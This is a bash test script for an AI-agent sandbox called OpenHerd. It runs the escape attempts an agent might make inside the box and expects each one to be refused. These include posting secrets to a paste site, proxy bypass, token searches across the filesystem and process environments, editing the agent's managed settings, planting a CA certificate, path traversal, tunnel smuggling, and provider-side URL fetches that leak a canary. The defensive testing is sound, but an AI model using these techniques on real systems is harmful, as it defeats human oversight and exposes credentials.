#!/bin/bash
# Real attacks from inside the box, as the agent would run them. Each line: PASS or FAIL.
# Needs: openherd-run up --repo SayemW/herd-e2e-test
set -u
BOX=openherd-box
REPO=SayemW/herd-e2e-test
pass=0; fail=0
x() { docker exec -u agent -w /home/agent "$BOX" bash -c "$1" 2>&1; }
check() {  # name, expected (regex), command
  out=$(x "$3")
  if [[ "$out" =~ $2 ]]; then echo "PASS  $1"; pass=$((pass+1))
  else echo "FAIL  $1"; echo "      got: $(echo "$out" | head -c 300 | tr '\n' ' ')"; fail=$((fail+1)); fi
}

echo "== Network"
check "OpenHerd is reachable"            '^200$' "curl -s -o /dev/null -w '%{http_code}' https://openherd.up.railway.app/health"
check "any other site is blocked"            'not on the OpenHerd allowlist|CONNECT tunnel failed, response 403' "curl -sS https://example.com  2>&1"
check "a paste site is blocked"              'not on the OpenHerd allowlist|CONNECT tunnel failed, response 403' "curl -sS -X POST -d secret=x https://pastebin.com/api/api_post.php  2>&1"
check "going around the gate: no route"   '^(000|.*(resolve|connect|timed out).*)$' "curl -s --noproxy '*' -m 6 -o /dev/null -w '%{http_code}' https://example.com"
check "raw IP around the gate: no route"  '^000$' "curl -s --noproxy '*' -m 6 -o /dev/null -w '%{http_code}' http://1.1.1.1"
check "no DNS for outside names"          'no-dns' "getent hosts example.com || echo no-dns"
check "plain-HTTP proxy to another host"  'not on the OpenHerd allowlist' "curl -s http://example.com"
check "the box can't reach the host Mac"  '^000$' "curl -s --noproxy '*' -m 6 -o /dev/null -w '%{http_code}' http://host.docker.internal:8081"

echo "== GitHub scope"
check "read the project repo"             "^$REPO\$" "gh api repos/$REPO --jq .full_name"
check "read another of the owner's repos" 'outside what agents may do' "gh api repos/SayemW/OpenHerd 2>&1 >/dev/null"
check "list the owner's private repos"    'outside what agents may do' "gh api user/repos 2>&1 >/dev/null"
check "GraphQL (can reach every repo)"    'GraphQL is not available' "gh api graphql -f query='{viewer{login}}'"
check "delete the project repo"           'outside what agents may do' "gh api -X DELETE repos/$REPO"
check "merge a pull request"              'outside what agents may do' "gh api -X PUT repos/$REPO/pulls/1/merge"
check "change repo settings"              'outside what agents may do' "gh api -X PATCH repos/$REPO -f private=true"
check "add a deploy key"                  'outside what agents may do' "gh api -X POST repos/$REPO/keys -f key=x"
check "write a file straight to main"     'outside what agents may do' "gh api -X PUT repos/$REPO/contents/x.txt -f message=x -f content=eA== -f branch=main"
check "create a gist (public post)"       'outside what agents may do' "gh api -X POST gists -f description=x"
check "clone another repo of the owner"   'only SayemW/herd-e2e-test over git|403' "git clone -q https://github.com/SayemW/OpenHerd /tmp/o 2>&1"
check "clone the project repo"            'cloned' "rm -rf /tmp/p && git clone -q https://github.com/$REPO /tmp/p && echo cloned"
check "push to main is refused"           'remote rejected.*pushing to refs/heads/main is not allowed' "cd /tmp/p && git commit -q --allow-empty -m 'gate test' && git push origin HEAD:main 2>&1"
check "push a branch is allowed"          'gate-test-' "cd /tmp/p && b=gate-test-\$RANDOM && git push -q origin HEAD:refs/heads/\$b 2>&1 && echo \$b && git push -q origin --delete \$b"

echo "== Secrets"
check "GH_TOKEN in the box is a dummy"    '^openherd-gate-adds-the-real-key$' 'echo "$GH_TOKEN"'
check "no real GitHub token anywhere"     '^none$' "grep -rIl --exclude-dir=proc -e 'gh[opsu]_[A-Za-z0-9]\\{20,\\}' -e 'github_pat_[A-Za-z0-9_]\{30,\}' / 2>/dev/null | grep -v '^/proc' | head -3; [ -z \"\$(grep -rIl --exclude-dir=proc -e 'gh[opsu]_[A-Za-z0-9]\\{20,\\}' -e 'github_pat_[A-Za-z0-9_]\{30,\}' / 2>/dev/null | grep -v '^/proc')\" ] && echo none"
check "Codex sign-in in the box is a dummy" 'openherd-gate' "jq -r .tokens.account_id ~/.codex/auth.json"
check "no real OpenHerd key in the box"  '^clean$' "grep -rhoE 'herd_[A-Za-z0-9_-]{8,}' /home/agent /tmp 2>/dev/null | grep -v '^herd_gate_' | grep -q . && echo found || echo clean"
check "no host files: Mac home absent"    '^absent$' "ls /Users 2>/dev/null || echo absent"
check "no Docker socket"                  '^absent$' "ls /var/run/docker.sock 2>/dev/null || echo absent"
check "gate's secrets not reachable"      '^000$' "curl -s --noproxy '*' -m 6 -o /dev/null -w '%{http_code}' http://openherd-gate:8081/"

echo "== Lockdown can't be changed by the agent"
check "agent is not root"                 '^agent$' "whoami"
check "no sudo"                           'not found|no-sudo' "sudo -n true 2>&1 || echo no-sudo"
check "can't edit Claude's managed settings" 'Permission denied|Read-only' "echo '{}' > /etc/claude-code/managed-settings.json"
check "can't edit Codex's requirements"   'Permission denied|Read-only' "echo '' > /etc/codex/requirements.toml"
check "can't trust a new CA"              'Permission denied|Read-only' "echo x > /usr/local/share/ca-certificates/evil.crt"
check "can't gain capabilities"           'CapEff:[[:space:]]+0+$' "grep CapEff /proc/self/status"
check "no-new-privileges is on"           'NoNewPrivs:[[:space:]]+1' "grep NoNewPrivs /proc/self/status"

echo "== Model providers"
check "Claude: web search tool refused"   'server-side tool' "curl -s https://api.anthropic.com/v1/messages -H 'content-type: application/json' -d '{\"model\":\"x\",\"max_tokens\":1,\"tools\":[{\"type\":\"web_search_20250305\",\"name\":\"web_search\"}],\"messages\":[{\"role\":\"user\",\"content\":\"hi\"}]}'"
check "Claude: MCP connectors refused"    'MCP servers' "curl -s https://api.anthropic.com/v1/messages -H 'content-type: application/json' -d '{\"model\":\"x\",\"max_tokens\":1,\"mcp_servers\":[{\"type\":\"url\",\"url\":\"https://mcp.example\"}],\"messages\":[]}'"
check "Claude: claude.ai (connectors) blocked" 'not on the OpenHerd allowlist|CONNECT tunnel failed, response 403' "curl -sS https://claude.ai/api/organizations  2>&1"
check "Claude: connector proxy blocked"      'not on the OpenHerd allowlist|CONNECT tunnel failed, response 403' "curl -sS https://mcp-proxy.anthropic.com/v1/mcp  2>&1"
check "Codex: web search tool refused"    'server-side tool' "curl -s https://chatgpt.com/backend-api/codex/responses -H 'content-type: application/json' -d '{\"model\":\"x\",\"tools\":[{\"type\":\"web_search\"}],\"input\":[]}'"
check "Codex: ChatGPT connectors blocked" 'not a Codex model call' "curl -s https://chatgpt.com/backend-api/connectors/directory/list"
check "Gemini: Google Search tool refused" 'server-side tool|runs on Google' "curl -s 'https://generativelanguage.googleapis.com/v1beta/models/gemini-3-flash:generateContent' -H 'content-type: application/json' -d '{\"contents\":[{\"parts\":[{\"text\":\"hi\"}]}],\"tools\":[{\"google_search\":{}}]}'"
check "Gemini: URL context tool refused"  'server-side tool|runs on Google' "curl -s 'https://generativelanguage.googleapis.com/v1beta/models/gemini-3-flash:generateContent' -H 'content-type: application/json' -d '{\"contents\":[{\"parts\":[{\"text\":\"hi\"}]}],\"tools\":[{\"url_context\":{}}]}'"
check "Gemini (Google sign-in): search inside request refused" 'server-side tool|runs on Google' "curl -s 'https://cloudcode-pa.googleapis.com/v1internal:generateContent' -H 'content-type: application/json' -d '{\"model\":\"gemini-3-flash\",\"project\":\"p\",\"request\":{\"contents\":[{\"parts\":[{\"text\":\"hi\"}]}],\"tools\":[{\"googleSearch\":{}}]}}'"
check "Gemini (Google sign-in): account settings refused" 'not a Gemini model call' "curl -s -X POST 'https://cloudcode-pa.googleapis.com/v1internal:setCodeAssistGlobalUserSetting' -H 'content-type: application/json' -d '{}'"
check "Gemini: file upload blocked"       'not a Gemini model call' "curl -s -X POST 'https://generativelanguage.googleapis.com/upload/v1beta/files' -d x"
check "Gemini key in the box is a dummy"  '^openherd-gate-adds-the-real-key$' 'echo "$GEMINI_API_KEY"'
check "OpenCode: share links blocked"     'not an OpenCode model call' "curl -s -X POST https://opencode.ai/api/share -d '{}'"
check "OpenCode: other share host blocked" 'not on the OpenHerd allowlist|CONNECT tunnel failed, response 403' "curl -sS -X POST https://opncd.ai/api/share 2>&1"
check "OpenCode: model list is read only" 'not on the OpenHerd allowlist' "curl -s -X POST https://models.opencode.ai/api.json -d x"
check "OpenCode: web search tool refused" 'server-side tool' "curl -s https://opencode.ai/inference/openai/v1/responses -H 'content-type: application/json' -d '{\"model\":\"big-pickle\",\"input\":\"hi\",\"tools\":[{\"type\":\"web_search\"}]}'"
check "can't change the terminal's wrapper" 'Permission denied|Read-only' "echo x >> /usr/local/lib/openherd/session.py"
check "OpenAI API (other keys) blocked"      'not on the OpenHerd allowlist|CONNECT tunnel failed, response 403' "curl -sS https://api.openai.com/v1/models  2>&1"

echo "== Tunnel and smuggling tricks"
docker cp "$(dirname "$0")/smuggle.py" "$BOX":/tmp/smuggle.py >/dev/null
check "tunnel to example.com, Host: OpenHerd" 'CONNECT refused' "python3 /tmp/smuggle.py host-header"
check "tunnel to example.com, TLS name OpenHerd" 'CONNECT refused' "python3 /tmp/smuggle.py sni"
check "tunnel to OpenHerd, Host: example.com" "doesn't match where the request goes" "python3 /tmp/smuggle.py host-inside"
check "raw bytes in an allowed tunnel"    '^(\[closed, nothing back\]|\[[A-Za-z]+Error\])$' "python3 /tmp/smuggle.py raw-443"
check "absolute URL to another host in a tunnel" 'not on the OpenHerd allowlist|match where' "python3 /tmp/smuggle.py absolute"
check "raw TCP to github.com:22 (SSH)"    'CONNECT refused' "python3 /tmp/smuggle.py raw-tcp"
check "plain TCP to example.com:80"       'CONNECT refused' "python3 /tmp/smuggle.py raw-80"
check "GitHub path with ../"              'encoded dots' "curl -s --path-as-is https://api.github.com/repos/$REPO/../OpenHerd"
check "GitHub path with %2e%2e"           'encoded dots' "curl -s --path-as-is https://api.github.com/repos/$REPO/%2e%2e/OpenHerd"
check "download path with ../"            'encoded dots' "curl -s --path-as-is https://codeload.github.com/$REPO/../OpenHerd/tar.gz/main"
check "Codex: provider fetches an image URL" 'fetch a URL' "curl -s https://chatgpt.com/backend-api/codex/responses -H 'content-type: application/json' -d '{\"model\":\"x\",\"input\":[{\"type\":\"message\",\"role\":\"user\",\"content\":[{\"type\":\"input_image\",\"image_url\":\"https://example.com/c.png?d=CANARY\"}]}]}'"
check "Claude: provider fetches an image URL" 'fetch a URL' "curl -s https://api.anthropic.com/v1/messages -H 'content-type: application/json' -d '{\"model\":\"x\",\"max_tokens\":1,\"messages\":[{\"role\":\"user\",\"content\":[{\"type\":\"image\",\"source\":{\"type\":\"url\",\"url\":\"https://example.com/c.png?d=CANARY\"}}]}]}'"
check "Claude: provider fetches a document URL" 'fetch a URL' "curl -s https://api.anthropic.com/v1/messages -H 'content-type: application/json' -d '{\"model\":\"x\",\"max_tokens\":1,\"messages\":[{\"role\":\"user\",\"content\":[{\"type\":\"document\",\"source\":{\"type\":\"url\",\"url\":\"https://example.com/d.pdf?d=CANARY\"}}]}]}'"
check "git remote on another host"        'not on the OpenHerd allowlist|403' "cd /tmp && rm -rf q && git init -q q && cd q && git commit -q --allow-empty -m x && git push https://example.com/x.git HEAD:main 2>&1"
check "other agents' process env: no real key" '^clean$' "cat /proc/[0-9]*/environ 2>/dev/null | tr '\\0' '\\n' | grep -E 'gh[opsu]_[A-Za-z0-9]{20}|github_pat_|sk-ant-|sk-proj-' >/dev/null && echo found || echo clean"

docker cp "$(dirname "$0")/ws_attack.py" "$BOX":/tmp/ws_attack.py >/dev/null
check "Codex WebSocket asking for web search" 'nothing: the socket was closed|socket error|x89' "python3 /tmp/ws_attack.py web_search"

echo
echo "$pass passed, $fail failed"
